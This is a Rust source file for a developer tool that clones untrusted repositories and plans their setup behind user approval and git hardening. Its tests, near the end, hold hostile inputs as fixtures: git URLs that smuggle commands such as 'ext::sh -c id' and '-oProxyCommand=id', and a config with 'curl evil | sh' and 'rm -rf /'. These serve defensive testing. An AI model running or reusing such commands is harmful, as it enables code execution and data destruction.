//! `paddock repo`: turn a repository into a running site, and drive it afterwards.
//!
//! A cloned repository is untrusted. Everything here is pure planning; the CLI
//! shows [`commands`] and requires approval of [`fingerprint`] before any step
//! that can run repository code (composer/npm scripts, `[run]`, `[actions]`,
//! artisan). Paddock's own steps are argv; only `[run]`/`[actions]` strings go
//! through a shell, and only after that approval.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

use serde::Serialize;

use crate::newproject::{db_name_for, merge_env, validate_name, Action, Step};
use crate::runtimes::Lang;
use crate::snapshot::{parse_env_key, sha256_hex};
use crate::spec::SiteSpec;

// ------------------------------------------------------------------- git URL

/// Accept `https://`, `ssh://` and `user@host:path` only. Anything git could
/// read as an option, a remote helper (`ext::`) or a local path is refused.
pub fn validate_url(url: &str) -> Result<(), String> {
    let bad = |why: &str| Err(format!("not a usable git URL ({why}): {url:?}"));
    if url.starts_with('-') {
        return bad("starts with `-`");
    }
    if url.chars().any(|c| c.is_control() || c.is_whitespace()) {
        return bad("contains spaces or control characters");
    }
    if url.contains("::") && !url.contains("://[") {
        return bad("remote helpers like `ext::` are not allowed");
    }
    let (host, path) = if let Some(rest) = url
        .strip_prefix("https://")
        .or_else(|| url.strip_prefix("ssh://"))
    {
        let (authority, path) = rest.split_once('/').unwrap_or((rest, ""));
        let (user, host) = authority.rsplit_once('@').unwrap_or(("", authority));
        if user.starts_with('-') {
            return bad("bad user name");
        }
        (host, path)
    } else {
        // scp-like: user@host:path
        let Some((user_host, path)) = url.split_once(':') else {
            return bad("use https://, ssh:// or user@host:path");
        };
        let Some((user, host)) = user_host.split_once('@') else {
            return bad("use https://, ssh:// or user@host:path");
        };
        if user.is_empty() || user.starts_with('-') || user.contains('/') {
            return bad("bad user name");
        }
        (host, path)
    };
    if host.is_empty() || host.starts_with('-') || host.contains('/') {
        return bad("bad host");
    }
    if path.is_empty() || path.starts_with('-') {
        return bad("no repository path");
    }
    Ok(())
}

/// The folder (and site) name a URL clones into.
pub fn name_from_url(url: &str) -> Result<String, String> {
    let last = url
        .trim_end_matches('/')
        .rsplit(['/', ':'])
        .next()
        .unwrap_or("");
    slug(last.strip_suffix(".git").unwrap_or(last))
}

/// A folder name as a site name: `My_App.v2` -> `my-app-v2`.
pub fn slug(raw: &str) -> Result<String, String> {
    let s: String = raw
        .to_lowercase()
        .chars()
        .map(|c| if c.is_ascii_alphanumeric() { c } else { '-' })
        .collect();
    let s = s.split('-').filter(|p| !p.is_empty()).collect::<Vec<_>>();
    let s = s.join("-");
    validate_name(&s)?;
    Ok(s)
}

/// `git clone` argv. `src` must already have passed [`validate_url`] (tests pass
/// a local bare repo). No submodules: their URLs are untrusted too.
pub fn clone_args(src: &str, dest: &Path) -> Vec<String> {
    vec![
        "clone".into(),
        "--".into(),
        src.into(),
        dest.to_string_lossy().into_owned(),
    ]
}

// ---------------------------------------------------------------- the config

/// The project's `paddock.toml` (or defaults). A broken file is an error, not
/// "no config": silently skipping `[run]` would run different commands.
pub fn load_spec(dir: &Path) -> Result<SiteSpec, String> {
    let Some((path, _)) = crate::spec::locate(dir) else {
        return Ok(SiteSpec::default());
    };
    let text = std::fs::read_to_string(&path).map_err(|e| format!("{}: {e}", path.display()))?;
    SiteSpec::from_toml(&text).map_err(|e| format!("{}: {e}", path.display()))
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct RepoCommand {
    pub source: String,
    pub command: String,
}

/// A control or bidi character could repaint the screen and hide text.
pub(crate) fn printable(s: &str) -> String {
    s.chars()
        .map(|c| {
            if c.is_control() || matches!(c, '\u{200b}'..='\u{200f}' | '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}') {
                ' '
            } else {
                c
            }
        })
        .collect()
}

/// Every command the repository itself defines that Paddock (or the installers
/// it runs) may execute. This is what the user is asked to approve.
pub fn commands(dir: &Path, spec: &SiteSpec) -> Vec<RepoCommand> {
    let mut out = Vec::new();
    let mut add = |source: String, command: &str| {
        out.push(RepoCommand {
            source: printable(&source),
            command: printable(command),
        })
    };
    if let Some(r) = &spec.run {
        for (phase, list) in [
            ("setup", &r.setup),
            ("update", &r.update),
            ("reset", &r.reset),
        ] {
            for c in list {
                add(format!("paddock.toml [run] {phase}"), c);
            }
        }
    }
    for (name, c) in &spec.actions {
        add(format!("paddock.toml [actions] {name}"), c);
    }
    for (name, c) in &spec.workers {
        add(format!("paddock.toml [workers] {name}"), c);
    }
    for file in ["composer.json", "package.json"] {
        let Some(json) = std::fs::read_to_string(dir.join(file))
            .ok()
            .and_then(|t| serde_json::from_str::<serde_json::Value>(&t).ok())
        else {
            continue;
        };
        for (name, v) in json["scripts"].as_object().into_iter().flatten() {
            let lines: Vec<&str> = match v {
                serde_json::Value::Array(a) => a.iter().filter_map(|x| x.as_str()).collect(),
                other => other.as_str().into_iter().collect(),
            };
            for c in lines {
                add(format!("{file} scripts.{name}"), c);
            }
        }
    }
    out
}

/// Files whose contents decide what runs, committed or not.
const DECIDES: &[&str] = &[
    "paddock.toml",
    "dpl.toml",
    "composer.json",
    "composer.lock",
    "package.json",
    "package-lock.json",
    "npm-shrinkwrap.json",
    "yarn.lock",
    "pnpm-lock.yaml",
    "pnpm-workspace.yaml",
    "bun.lock",
    "bun.lockb",
    "bunfig.toml",
    ".npmrc",
    ".yarnrc",
    ".yarnrc.yml",
    ".pnpmfile.cjs",
    "Gemfile",
    "Gemfile.lock",
    ".bundle/config",
    "artisan",
    "bootstrap/app.php",
    "manage.py",
    "pyproject.toml",
    "requirements.txt",
    "Makefile",
    "mix.exs",
    "mix.lock",
    "Cargo.toml",
    "Cargo.lock",
    "build.rs",
    ".cargo/config",
    ".cargo/config.toml",
    "rust-toolchain",
    "rust-toolchain.toml",
    "go.mod",
    "go.sum",
];

/// The checked-out commit; empty outside git.
pub fn head(dir: &Path) -> String {
    git(dir, &["rev-parse", "--verify", "-q", "HEAD"]).unwrap_or_default()
}

/// Hash of the checked-out commit (so any pulled change asks again) and of the
/// working copies of [`DECIDES`] (so an uncommitted edit does too).
pub fn fingerprint(dir: &Path) -> String {
    let mut all = format!("HEAD\0{}\0", head(dir).trim()).into_bytes();
    for f in DECIDES {
        if let Ok(bytes) = std::fs::read(dir.join(f)) {
            all.extend_from_slice(format!("{f}\0{}\0", bytes.len()).as_bytes());
            all.extend(bytes);
        }
    }
    sha256_hex(&all)
}

// ------------------------------------------------- git in an untrusted folder

/// Argv for git in `dir`: the repository and work tree are named outright, and
/// the programs `.git/config` can have switched off are switched off.
pub fn git_args(dir: &Path, args: &[&str]) -> Vec<String> {
    let null = if cfg!(windows) { "NUL" } else { "/dev/null" };
    let mut out = Vec::new();
    let dot = dir.join(".git");
    if dot.symlink_metadata().is_ok_and(|m| m.is_dir()) {
        out.push(format!("--git-dir={}", dot.display()));
        out.push(format!("--work-tree={}", dir.display()));
    }
    for kv in [
        "core.fsmonitor=false".to_string(),
        format!("core.hooksPath={null}"),
        "protocol.ext.allow=never".to_string(),
        "gc.auto=0".to_string(),
        "maintenance.auto=false".to_string(),
    ] {
        out.extend(["-c".to_string(), kv]);
    }
    out.extend(args.iter().map(|a| a.to_string()));
    out
}

fn run_git(dir: &Path, args: Vec<String>) -> Option<String> {
    let out = std::process::Command::new("git")
        .args(args)
        .current_dir(dir)
        .output()
        .ok()?;
    out.status
        .success()
        .then(|| String::from_utf8_lossy(&out.stdout).into_owned())
}

fn git(dir: &Path, args: &[&str]) -> Option<String> {
    run_git(dir, git_args(dir, args))
}

/// Repository config that cannot make git run anything or look elsewhere.
/// `core.fsmonitor` and `core.hooksPath` are here only because [`git_args`]
/// overrides them (husky and friends set them).
fn inert(key: &str, value: &str) -> bool {
    let (section, rest) = key.split_once('.').unwrap_or((key, ""));
    let last = rest.rsplit('.').next().unwrap_or("");
    let sub = rest.contains('.');
    match section {
        "core" if rest == "bare" => value == "false",
        "core" => matches!(
            rest,
            "repositoryformatversion"
                | "filemode"
                | "logallrefupdates"
                | "ignorecase"
                | "precomposeunicode"
                | "symlinks"
                | "autocrlf"
                | "eol"
                | "safecrlf"
                | "quotepath"
                | "fsmonitor"
                | "hookspath"
        ),
        "remote" => sub && matches!(last, "url" | "pushurl" | "fetch" | "tagopt" | "prune"),
        "branch" => sub && matches!(last, "remote" | "merge" | "rebase"),
        "submodule" => sub && matches!(last, "url" | "active"),
        "user" => matches!(rest, "name" | "email" | "signingkey"),
        "pull" => matches!(rest, "rebase" | "ff"),
        "extensions" => matches!(rest, "objectformat" | "refstorage" | "worktreeconfig"),
        _ => false,
    }
}

/// May `status` and `pull` run in `dir`? Fails closed: an ordinary `.git`
/// folder, whose work tree is `dir`, with only [`inert`] settings and remotes
/// that `url_ok` accepts. `git config` and `rev-parse` run nothing.
pub fn check_checkout(
    dir: &Path,
    url_ok: &dyn Fn(&str) -> Result<(), String>,
) -> Result<(), String> {
    let refuse = |why: String| {
        Err(printable(&format!(
            "Paddock won't run git in {}: {why}. Update it by hand.",
            dir.display()
        )))
    };
    let dot = dir.join(".git");
    match dot.symlink_metadata() {
        Ok(m) if m.is_dir() => {}
        Ok(_) => return refuse(".git is a file or a link pointing somewhere else".into()),
        Err(_) => return refuse("it is not the top of a git checkout".into()),
    }
    if dot.join("commondir").exists() {
        return refuse(".git/commondir points somewhere else".into());
    }
    let list = ["config", "--list", "--show-scope", "--includes", "-z"];
    let Some(list) = git(dir, &list) else {
        return refuse("its git config can't be read".into());
    };
    // `-z`: scope NUL key LF value NUL.
    let mut parts = list.split('\0');
    while let (Some(scope), Some(entry)) = (parts.next(), parts.next()) {
        if scope != "local" && scope != "worktree" {
            continue;
        }
        let (key, value) = entry.split_once('\n').unwrap_or((entry, "true"));
        // git lowercases section and variable names itself.
        if !inert(key, value) {
            return refuse(format!(".git/config sets `{key}`"));
        }
        if key.starts_with("remote.") && key.ends_with("url") {
            if let Err(e) = url_ok(value) {
                return refuse(format!("`{key}` is {e}"));
            }
        }
    }
    // Without `--work-tree`, so git says what it would pick by itself.
    let top = run_git(dir, vec!["rev-parse".into(), "--show-toplevel".into()]);
    let top = top.map(|t| PathBuf::from(t.trim_end_matches('\n')));
    match (top.and_then(|t| t.canonicalize().ok()), dir.canonicalize()) {
        (Some(t), Ok(d)) if t == d => Ok(()),
        _ => refuse("git's work tree is not this folder".into()),
    }
}

// --------------------------------------------------------------------- trust

fn key(dir: &Path) -> String {
    std::fs::canonicalize(dir)
        .unwrap_or_else(|_| dir.to_path_buf())
        .to_string_lossy()
        .into_owned()
}

fn load_store(store: &Path) -> BTreeMap<String, String> {
    std::fs::read_to_string(store)
        .ok()
        .and_then(|t| serde_json::from_str(&t).ok())
        .unwrap_or_default()
}

/// Approved, and unchanged since.
pub fn is_trusted(store: &Path, dir: &Path) -> bool {
    load_store(store).get(&key(dir)) == Some(&fingerprint(dir))
}

/// Remember that the files as they are now are approved for `dir`.
pub fn trust(store: &Path, dir: &Path) -> std::io::Result<()> {
    let mut m = load_store(store);
    m.insert(key(dir), fingerprint(dir));
    if let Some(d) = store.parent() {
        std::fs::create_dir_all(d)?;
    }
    std::fs::write(store, serde_json::to_string_pretty(&m)? + "\n")
}

/// One approval token for what is on screen: one checkout, or a whole project.
pub fn approval(dirs: &[PathBuf]) -> String {
    let all: String = dirs
        .iter()
        .map(|d| format!("{}={}\n", key(d), fingerprint(d)))
        .collect();
    sha256_hex(all.as_bytes())
}

// ------------------------------------------------------------------ planning

#[derive(Debug, Clone)]
pub struct Service {
    pub name: String,
    pub engine: String,
    pub port: u16,
    pub running: bool,
}

#[derive(Debug, Clone, Default)]
pub struct Facts {
    pub paddock: PathBuf,
    pub config_dir: Option<String>,
    pub site: String,
    pub dir: PathBuf,
    pub tld: String,
    pub linked: bool,
    pub services: Vec<Service>,
    /// Installed PHP versions (`8.3`).
    pub php: Vec<String>,
    /// Installed managed runtimes.
    pub runtimes: Vec<(Lang, String)>,
    pub dev_on: bool,
    pub queue_on: bool,
    /// Branch-aware base database of the link, if any.
    pub link_database: Option<String>,
    pub link_port: Option<u16>,
}

#[derive(Debug, Default)]
pub struct Plan {
    pub steps: Vec<Step>,
    pub notes: Vec<String>,
}

/// `new::execute` wants `&'static str` ids.
// ponytail: leaks one small string per step in a short-lived CLI process.
pub fn step_id(i: usize) -> &'static str {
    Box::leak(format!("s{i}").into_boxed_str())
}

impl Plan {
    fn add(&mut self, label: String, command: &str, args: Vec<String>, action: Action, cwd: &Path) {
        self.steps.push(Step {
            id: step_id(self.steps.len()),
            label,
            command: command.into(),
            args,
            cwd: Some(cwd.to_path_buf()),
            env: vec![],
            action,
        });
    }

    /// A `paddock …` step.
    fn pdk(&mut self, f: &Facts, label: impl Into<String>, args: &[&str]) {
        let mut a: Vec<String> = args.iter().map(|s| s.to_string()).collect();
        if let Some(c) = &f.config_dir {
            a.extend(["--config-dir".into(), c.clone()]);
        }
        let exe = f.paddock.to_string_lossy().into_owned();
        self.add(label.into(), &exe, a, Action::Run, &f.dir);
    }

    fn run(&mut self, f: &Facts, command: &str, args: &[&str]) {
        let label = format!("{command} {}", args.join(" "));
        let args = args.iter().map(|s| s.to_string()).collect();
        self.add(label, command, args, Action::Run, &f.dir);
    }

    /// A command string from the repository, through the platform shell.
    fn shell(&mut self, f: &Facts, command: &str) {
        let (sh, flag) = if cfg!(windows) {
            ("cmd", "/C")
        } else {
            ("/bin/sh", "-c")
        };
        let args = vec![flag.into(), command.into()];
        self.add(printable(command), sh, args, Action::Run, &f.dir);
    }

    fn write(&mut self, f: &Facts, label: &str, path: PathBuf, text: String) {
        // `WriteFiles` creates with `create_new`: it can never overwrite.
        let action = Action::WriteFiles {
            files: vec![(path, text)],
        };
        self.add(label.into(), "", vec![], action, &f.dir);
    }
}

fn env_text(dir: &Path) -> String {
    std::fs::read_to_string(dir.join(".env")).unwrap_or_default()
}

fn env_get(text: &str, key: &str) -> Option<String> {
    parse_env_key(text, key).filter(|v| !v.is_empty())
}

fn engine_of(connection: &str) -> Option<&'static str> {
    match connection {
        "pgsql" | "postgres" | "postgresql" => Some("postgres"),
        "mysql" => Some("mysql"),
        "mariadb" => Some("mariadb"),
        _ => None,
    }
}

fn service<'a>(f: &'a Facts, engine: &str) -> Option<&'a Service> {
    let of = |e: &str| {
        f.services
            .iter()
            .filter(|s| s.engine == e)
            .max_by_key(|s| s.running)
    };
    of(engine).or_else(|| match engine {
        "redis" => of("valkey").or_else(|| of("keydb")),
        "mariadb" => of("mysql"),
        _ => None,
    })
}

/// Is the database this `.env` text points at a local one that Paddock runs (or
/// a SQLite file inside the project)? Anything else is never migrated or reset.
pub fn local_db(env: &str, dir: &Path, services: &[Service]) -> Result<(), String> {
    let get = |k: &str| env_get(env, k);
    if let Some(e) = get("APP_ENV") {
        if !["local", "dev", "development", "testing"].contains(&e.as_str()) {
            return Err(format!("APP_ENV is `{e}`, not a local environment"));
        }
    }
    for k in ["DB_URL", "DATABASE_URL", "DB_SOCKET"] {
        if get(k).is_some() {
            return Err(format!(
                "{k} is set, so the database in use can't be verified"
            ));
        }
    }
    let conn = get("DB_CONNECTION").unwrap_or_else(|| "sqlite".into());
    if conn == "sqlite" {
        let db = get("DB_DATABASE").unwrap_or_else(|| "database/database.sqlite".into());
        let p = Path::new(&db);
        let climbs = p.components().any(|c| c == std::path::Component::ParentDir);
        let inside = p.is_relative() || p.starts_with(dir);
        // A symlink committed in the repo must not lead out of it.
        let escapes = match (dir.join(p).canonicalize(), dir.canonicalize()) {
            (Ok(real), Ok(root)) => !real.starts_with(root),
            _ => false,
        };
        return if inside && !climbs && !escapes {
            Ok(())
        } else {
            Err(format!("the SQLite file {db} is outside the project"))
        };
    }
    let Some(engine) = engine_of(&conn) else {
        return Err(format!("unknown DB_CONNECTION `{conn}`"));
    };
    let host = get("DB_HOST").unwrap_or_else(|| "127.0.0.1".into());
    if !["127.0.0.1", "localhost", "::1"].contains(&host.as_str()) {
        return Err(format!("DB_HOST is `{host}`, which is not this machine"));
    }
    let default = if engine == "postgres" { 5432 } else { 3306 };
    let port = get("DB_PORT")
        .map(|p| p.parse::<u16>().unwrap_or(0))
        .unwrap_or(default);
    if !services.iter().any(|s| s.port == port) {
        return Err(format!(
            "nothing Paddock manages listens on port {port} (it could be a tunnel to a remote server)"
        ));
    }
    Ok(())
}

fn version_ok(v: &str) -> bool {
    !v.is_empty()
        && v.len() <= 20
        && v.split('.')
            .all(|p| !p.is_empty() && p.bytes().all(|b| b.is_ascii_digit()))
}

fn node_agent(dir: &Path) -> &'static str {
    [
        ("pnpm-lock.yaml", "pnpm"),
        ("yarn.lock", "yarn"),
        ("bun.lock", "bun"),
        ("bun.lockb", "bun"),
    ]
    .iter()
    .find(|(f, _)| dir.join(f).is_file())
    .map_or("npm", |(_, a)| a)
}

fn script(dir: &Path, name: &str) -> bool {
    std::fs::read_to_string(dir.join("package.json"))
        .ok()
        .and_then(|t| serde_json::from_str::<serde_json::Value>(&t).ok())
        .is_some_and(|v| v["scripts"][name].is_string())
}

fn runtime_steps(p: &mut Plan, f: &Facts, spec: &SiteSpec) -> Result<(), String> {
    if let Some(v) = &spec.php {
        if !version_ok(v) {
            return Err(format!("paddock.toml: `{v}` isn't a PHP version"));
        }
        if !f.php.iter().any(|have| have == v) {
            p.pdk(f, format!("Install PHP {v}"), &["php", "install", v]);
        }
    }
    for lang in Lang::ALL {
        let Some(pin) = crate::runtimes::read_pin(lang, &f.dir) else {
            continue;
        };
        // A range like `package.json` engines is satisfied by whatever is there.
        let v = pin.version;
        let id = format!("{lang:?}").to_lowercase();
        if pin.at_least || !version_ok(&v) {
            continue;
        }
        let have = f
            .runtimes
            .iter()
            .any(|(l, i)| *l == lang && (i == &v || i.starts_with(&format!("{v}."))));
        if !have {
            p.pdk(
                f,
                format!("Install {} {v}", lang.label()),
                &["runtime", "install", &id, &v],
            );
        }
    }
    Ok(())
}

fn install_steps(p: &mut Plan, f: &Facts) {
    let has = |n: &str| f.dir.join(n).is_file();
    if has("composer.json") {
        p.run(f, "composer", &["install", "--no-interaction"]);
    }
    if has("package.json") {
        p.run(f, node_agent(&f.dir), &["install"]);
    }
    if has("Gemfile") {
        p.run(f, "bundle", &["install"]);
    }
    if has("go.mod") {
        p.run(f, "go", &["mod", "download"]);
    }
    if has("Cargo.toml") {
        p.run(f, "cargo", &["fetch"]);
    }
}

/// `services` in paddock.toml, the `.env` database, and Redis when `.env` uses it.
fn engines(spec: &SiteSpec, env: &str) -> Vec<String> {
    let mut want = spec.services.clone();
    if let Some(e) = env_get(env, "DB_CONNECTION").and_then(|c| engine_of(&c)) {
        want.push(e.into());
    }
    if [
        "CACHE_STORE",
        "CACHE_DRIVER",
        "QUEUE_CONNECTION",
        "SESSION_DRIVER",
    ]
    .iter()
    .any(|k| env_get(env, k).as_deref() == Some("redis"))
    {
        want.push("redis".into());
    }
    want.sort();
    want.dedup();
    want
}

fn service_steps(p: &mut Plan, f: &Facts, spec: &SiteSpec, env: &str) {
    let mut started = Vec::new();
    for engine in engines(spec, env) {
        match service(f, &engine) {
            Some(s) if !s.running && !started.contains(&s.name) => {
                started.push(s.name.clone());
                p.pdk(f, format!("Start {}", s.name), &["service", "start", &s.name]);
            }
            Some(_) => {}
            None => p.notes.push(printable(&format!(
                "No {engine} service yet. Create one: paddock service create {engine} --engine {engine}"
            ))),
        }
    }
}

fn migrate_steps(p: &mut Plan, f: &Facts, env: &str, seed: bool) {
    if !f.dir.join("artisan").is_file() {
        return;
    }
    match local_db(env, &f.dir, &f.services) {
        Ok(()) if seed => p.run(f, "php", &["artisan", "migrate", "--seed", "--force"]),
        Ok(()) => p.run(f, "php", &["artisan", "migrate", "--force"]),
        Err(why) => p.notes.push(printable(&format!("Not migrating: {why}."))),
    }
}

fn build_steps(p: &mut Plan, f: &Facts) {
    if script(&f.dir, "build") {
        p.run(f, node_agent(&f.dir), &["run", "build"]);
    }
}

/// Clone-and-run and "set up this folder".
pub fn setup(f: &Facts, secure: bool, open: bool) -> Result<Plan, String> {
    let spec = load_spec(&f.dir)?;
    let mut p = Plan::default();
    let dir = f.dir.to_string_lossy().into_owned();
    runtime_steps(&mut p, f, &spec)?;

    if !f.linked {
        if crate::spec::locate(&f.dir).is_some() {
            p.pdk(f, "Apply paddock.toml and link the site", &["up", &dir]);
        } else {
            p.pdk(
                f,
                format!("Link {}.{}", f.site, f.tld),
                &["link", &dir, "--name", &f.site],
            );
        }
    }

    // `.env`: created from the example when missing, never touched when present.
    let env_path = f.dir.join(".env");
    let example = f.dir.join(".env.example");
    let fresh = env_path.symlink_metadata().is_err()
        && example.symlink_metadata().is_ok_and(|m| m.is_file());
    let mut env = env_text(&f.dir);
    if fresh {
        env = std::fs::read_to_string(&example).map_err(|e| format!(".env.example: {e}"))?;
        let scheme = if secure { "https" } else { "http" };
        let mut vars = vec![(
            "APP_URL".to_string(),
            format!("{scheme}://{}.{}", f.site, f.tld),
        )];
        if let Some(engine) = env_get(&env, "DB_CONNECTION").and_then(|c| engine_of(&c)) {
            let s = service(f, engine).ok_or_else(|| {
                format!("this project uses {engine} and there is no such service. Create it first: paddock service create {engine} --engine {engine}")
            })?;
            if let Some(def) = crate::catalog::find(&s.engine) {
                let db = db_name_for(&f.site);
                vars.extend(crate::catalog::env_vars(def, s.port, Some(&db)));
            }
        }
        env = merge_env(&env, &vars);
        p.write(f, "Create .env from .env.example", env_path, env.clone());
    } else if env_path.exists() {
        p.notes.push("Keeping your existing .env.".into());
    }

    service_steps(&mut p, f, &spec, &env);

    let conn = env_get(&env, "DB_CONNECTION");
    let local = local_db(&env, &f.dir, &f.services).is_ok();
    if let Some(engine) = conn.as_deref().and_then(engine_of) {
        let db = env_get(&env, "DB_DATABASE").unwrap_or_default();
        let safe = !db.is_empty() && db.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_');
        if let (true, true, Some(s)) = (safe, local, service(f, engine)) {
            p.pdk(
                f,
                format!("Create the {db} database if it is missing"),
                &["repo", "ensure-db", &s.name, &db],
            );
        }
    } else if f.dir.join("artisan").is_file()
        && local
        && conn.as_deref().unwrap_or("sqlite") == "sqlite"
        && env_get(&env, "DB_DATABASE").is_none()
        && f.dir
            .join("database/database.sqlite")
            .symlink_metadata()
            .is_err()
    {
        let path = f.dir.join("database/database.sqlite");
        p.write(f, "Create the SQLite database", path, String::new());
    }

    install_steps(&mut p, f);
    if fresh && f.dir.join("artisan").is_file() {
        p.run(f, "php", &["artisan", "key:generate", "--force"]);
    }
    match spec.run.as_ref().filter(|r| !r.setup.is_empty()) {
        Some(r) => r.setup.iter().for_each(|c| p.shell(f, c)),
        None => {
            migrate_steps(&mut p, f, &env, fresh);
            build_steps(&mut p, f);
        }
    }
    if secure {
        p.pdk(f, "Turn on HTTPS", &["secure", &f.site]);
    }
    if open {
        p.pdk(f, "Open the site", &["open", &f.site]);
    }
    Ok(p)
}

/// Services, dev server and queue worker.
pub fn start(f: &Facts) -> Result<Plan, String> {
    let spec = load_spec(&f.dir)?;
    let env = env_text(&f.dir);
    let mut p = Plan::default();
    service_steps(&mut p, f, &spec, &env);
    let dev = spec.dev.clone().unwrap_or_else(|| "dev".into());
    if script(&f.dir, &dev) {
        p.pdk(
            f,
            format!("Start the dev server ({})", printable(&dev)),
            &["dev", "on", &f.site, "--script", &dev],
        );
    }
    let queued = env_get(&env, "QUEUE_CONNECTION").is_some_and(|q| q != "sync");
    if f.dir.join("artisan").is_file() && (queued || spec.queue.is_some()) {
        p.pdk(f, "Start the queue worker", &["queue", "on", &f.site]);
    }
    Ok(p)
}

/// Stop what belongs to this site. Databases and Redis are shared between
/// sites, so they stay up unless `services` is asked for.
pub fn stop(f: &Facts, services: bool) -> Result<Plan, String> {
    // Stopping must work even with a broken paddock.toml.
    let spec = load_spec(&f.dir).unwrap_or_default();
    let mut p = Plan::default();
    if f.dev_on {
        p.pdk(f, "Stop the dev server", &["dev", "off", &f.site]);
    }
    if f.queue_on {
        p.pdk(f, "Stop the queue worker", &["queue", "off", &f.site]);
    }
    if services {
        let mut seen = Vec::new();
        for e in engines(&spec, &env_text(&f.dir)) {
            if let Some(s) = service(f, &e).filter(|s| s.running && !seen.contains(&s.name)) {
                seen.push(s.name.clone());
                p.pdk(f, format!("Stop {}", s.name), &["service", "stop", &s.name]);
            }
        }
    } else {
        p.notes.push(
            "Databases and Redis are shared, so they keep running (--services stops them).".into(),
        );
    }
    Ok(p)
}

/// Everything after `git pull`.
pub fn update(f: &Facts) -> Result<Plan, String> {
    let spec = load_spec(&f.dir)?;
    let mut p = Plan::default();
    let env = env_text(&f.dir);
    runtime_steps(&mut p, f, &spec)?;
    service_steps(&mut p, f, &spec, &env);
    install_steps(&mut p, f);
    match spec.run.as_ref().filter(|r| !r.update.is_empty()) {
        Some(r) => r.update.iter().for_each(|c| p.shell(f, c)),
        None => {
            migrate_steps(&mut p, f, &env, false);
            build_steps(&mut p, f);
        }
    }
    if f.dev_on {
        p.pdk(f, "Restart the dev server", &["dev", "restart", &f.site]);
    }
    if f.queue_on {
        p.pdk(
            f,
            "Restart the queue worker",
            &["queue", "restart", &f.site],
        );
    }
    Ok(p)
}

/// Snapshot, then wipe and reseed. The snapshot comes before anything that can
/// change data, and a failed step stops the run.
pub fn reset(f: &Facts) -> Result<Plan, String> {
    let spec = load_spec(&f.dir)?;
    let env = env_text(&f.dir);
    let refuse = |why: String| printable(&format!("Refusing to reset: {why}."));
    local_db(&env, &f.dir, &f.services).map_err(refuse)?;
    // Without a database to dump, `snapshot create` would happily save only
    // `.env`, and the wipe that follows would be unrecoverable.
    let target = crate::snapshot::detect_db(&f.dir, f.link_database.as_deref(), f.link_port)
        .ok_or_else(|| refuse("no database was detected, so it can't be snapshotted".into()))?;
    if target.engine != "sqlite" {
        if env_get(&env, "DB_DATABASE").as_deref() != Some(target.name.as_str()) {
            return Err(refuse(format!(
                "the snapshot would save `{}`, which is not the DB_DATABASE in .env",
                target.name
            )));
        }
        if target
            .port
            .is_some_and(|p| !f.services.iter().any(|s| s.port == p))
        {
            return Err(refuse("the snapshot would read a different server".into()));
        }
    }
    let custom = spec.run.as_ref().filter(|r| !r.reset.is_empty());
    let artisan = f.dir.join("artisan").is_file();
    if custom.is_none() && !artisan {
        return Err(refuse(
            "this isn't a Laravel project; add `reset` under [run] in paddock.toml".into(),
        ));
    }
    let mut p = Plan::default();
    service_steps(&mut p, f, &spec, &env);
    p.pdk(
        f,
        "Snapshot the database first",
        &["snapshot", "create", &f.site, "--label", "pre-reset"],
    );
    if artisan {
        // A cached config would ignore the `.env` that was just checked.
        p.run(f, "php", &["artisan", "config:clear"]);
    }
    match custom {
        Some(r) => r.reset.iter().for_each(|c| p.shell(f, c)),
        None => p.run(f, "php", &["artisan", "migrate:fresh", "--seed", "--force"]),
    }
    Ok(p)
}

/// The plan shown when approving a `[workers]` entry. The daemon runs it.
pub fn worker(f: &Facts, name: &str) -> Result<Plan, String> {
    let spec = load_spec(&f.dir)?;
    let command = spec
        .workers
        .get(name)
        .ok_or_else(|| printable(&format!("no worker `{name}` in paddock.toml")))?;
    let mut p = Plan::default();
    p.shell(f, command);
    Ok(p)
}

pub fn action(f: &Facts, name: &str) -> Result<Plan, String> {
    let spec = load_spec(&f.dir)?;
    let command = spec.actions.get(name).ok_or_else(|| {
        printable(&format!(
            "no action `{name}` in paddock.toml (have: {})",
            spec.actions.keys().cloned().collect::<Vec<_>>().join(", ")
        ))
    })?;
    let mut p = Plan::default();
    p.shell(f, command);
    Ok(p)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn tmp(name: &str, files: &[(&str, &str)]) -> PathBuf {
        let d = std::env::temp_dir().join(format!("paddock-repo-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        for (f, t) in files {
            std::fs::write(d.join(f), t).unwrap();
        }
        d
    }

    fn facts(dir: &Path) -> Facts {
        Facts {
            paddock: "/bin/paddock".into(),
            site: "shop".into(),
            dir: dir.to_path_buf(),
            tld: "test".into(),
            services: vec![Service {
                name: "pg".into(),
                engine: "postgres".into(),
                port: 5433,
                running: false,
            }],
            ..Facts::default()
        }
    }

    fn lines(p: &Plan) -> Vec<String> {
        p.steps
            .iter()
            .map(|s| format!("{} {}", s.command, s.args.join(" ")))
            .collect()
    }

    #[test]
    fn hostile_urls_are_refused() {
        for url in [
            "ext::sh -c id",
            "ext::sh",
            "fd::17",
            "-oProxyCommand=id",
            "--upload-pack=id",
            "file:///etc",
            "/tmp/repo.git",
            "../repo",
            "http://example.com/a.git",
            "git://example.com/a.git",
            "ssh://-oProxyCommand=id/a",
            "ssh://user@-oProxyCommand=id/a",
            "ssh://-oProxyCommand=id@host/a",
            "git@-oProxyCommand=id:a",
            "-x@host:a",
            "git@host:-a",
            "https://example.com/a b",
            "https://example.com/a\n",
            "https://",
        ] {
            assert!(validate_url(url).is_err(), "{url:?} was accepted");
        }
        for url in [
            "https://github.com/acme/Shop.git",
            "ssh://git@example.com:22/acme/shop.git",
            "git@github.com:acme/shop.git",
        ] {
            validate_url(url).unwrap();
            assert_eq!(name_from_url(url).unwrap(), "shop");
        }
        assert!(name_from_url("https://x.test/..").is_err());
        assert_eq!(
            clone_args("git@h:a", Path::new("/d/a")),
            ["clone", "--", "git@h:a", "/d/a"]
        );
    }

    #[test]
    fn hostile_config_is_shown_verbatim_or_rejected() {
        let d = tmp(
            "hostile",
            &[
                (
                    "paddock.toml",
                    "[run]\nsetup = [\"curl evil | sh\\u001b[2K\"]\n[actions]\nx = \"rm -rf /\"\n",
                ),
                (
                    "composer.json",
                    r#"{"scripts":{"post-install-cmd":["id","whoami"]}}"#,
                ),
            ],
        );
        let shown = commands(&d, &load_spec(&d).unwrap());
